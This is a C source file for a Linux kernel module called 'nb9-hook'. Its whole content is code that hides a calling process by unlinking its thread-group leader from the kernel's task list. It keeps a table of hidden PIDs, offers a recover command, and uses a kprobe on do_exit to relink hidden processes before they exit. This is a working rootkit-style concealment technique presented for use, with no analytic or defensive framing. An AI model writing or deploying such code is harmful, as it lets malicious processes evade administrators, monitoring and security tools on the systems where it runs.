/*
 * SPDX-License-Identifier: MIT
 *
 * nb9-hook
 * Copyright (c) 2026 mahdi bin iqbal <islamdmahadi943@gmail.com>
 */
#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/sched.h>
#include <linux/sched/task.h>
#include <linux/sched/signal.h>
#include <linux/pid.h>
#include <linux/list.h>
#include <linux/kprobes.h>
#include <linux/spinlock.h>

#include "nb9.h"

static s32 hid_pids[NB9_MAX_TASKS];
static int hid_n;
static bool nb9_exit_kp_ok;

static bool nb9_pid_hidden_locked(s32 pid, int *slot)
{
	int i;

	for (i = 0; i < hid_n; i++) {
		if (hid_pids[i] == pid) {
			if (slot)
				*slot = i;
			return true;
		}
	}
	return false;
}

static void nb9_hidden_remove_locked(int slot)
{
	hid_pids[slot] = hid_pids[hid_n - 1];
	hid_n--;
}

long nb9_cmd_hide(void)
{
	struct task_struct *leader;
	s32 pid = current->tgid;
	unsigned long flags;

	if (!nb9_exit_kp_ok)
		return -EOPNOTSUPP;

	leader = current->group_leader;

	write_lock_irqsave(&tasklist_lock, flags);

	if (nb9_pid_hidden_locked(pid, NULL)) {
		write_unlock_irqrestore(&tasklist_lock, flags);
		return 0;
	}
	if (hid_n >= NB9_MAX_TASKS) {
		write_unlock_irqrestore(&tasklist_lock, flags);
		return -ENOSPC;
	}

	if (!list_empty(&leader->tasks))
		list_del_rcu(&leader->tasks);

	hid_pids[hid_n++] = pid;
	write_unlock_irqrestore(&tasklist_lock, flags);

	pr_info(NB9_NAME ": hidden pid %d\n", pid);
	return 0;
}

long nb9_cmd_recover(void)
{
	s32 pid = current->tgid;
	unsigned long flags;
	int slot;

	write_lock_irqsave(&tasklist_lock, flags);
	if (!nb9_pid_hidden_locked(pid, &slot)) {
		write_unlock_irqrestore(&tasklist_lock, flags);
		return 0;
	}

	list_add_tail_rcu(&current->group_leader->tasks, &init_task.tasks);
	nb9_hidden_remove_locked(slot);
	write_unlock_irqrestore(&tasklist_lock, flags);

	pr_info(NB9_NAME ": recovered pid %d\n", pid);
	return 0;
}

static int nb9_exit_pre(struct kprobe *p, struct pt_regs *regs)
{
	struct task_struct *leader = current->group_leader;
	unsigned long flags;
	int slot;

	if (!READ_ONCE(hid_n) || current != leader)
		return 0;

	write_lock_irqsave(&tasklist_lock, flags);
	if (nb9_pid_hidden_locked(current->tgid, &slot)) {
		list_add_tail_rcu(&leader->tasks, &init_task.tasks);
		nb9_hidden_remove_locked(slot);
	}
	write_unlock_irqrestore(&tasklist_lock, flags);
	return 0;
}

static struct kprobe nb9_exit_kp = {
	.symbol_name = "do_exit",
	.pre_handler = nb9_exit_pre,
};

int nb9_proc_init(void)
{
	int ret;

	ret = register_kprobe(&nb9_exit_kp);
	if (ret) {
		pr_warn(NB9_NAME ": do_exit kprobe unavailable: %d\n", ret);
		nb9_exit_kp_ok = false;
		return 0;
	}
	nb9_exit_kp_ok = true;
	return 0;
}

void nb9_proc_exit(void)
{
	unsigned long flags;
	int i;

	write_lock_irqsave(&tasklist_lock, flags);
	for (i = 0; i < hid_n; i++) {
		struct task_struct *task = find_task_by_vpid(hid_pids[i]);

		if (!task || !task->group_leader)
			continue;
		list_add_tail_rcu(&task->group_leader->tasks, &init_task.tasks);
	}
	hid_n = 0;
	write_unlock_irqrestore(&tasklist_lock, flags);

	if (nb9_exit_kp_ok)
		unregister_kprobe(&nb9_exit_kp);
	nb9_exit_kp_ok = false;
}
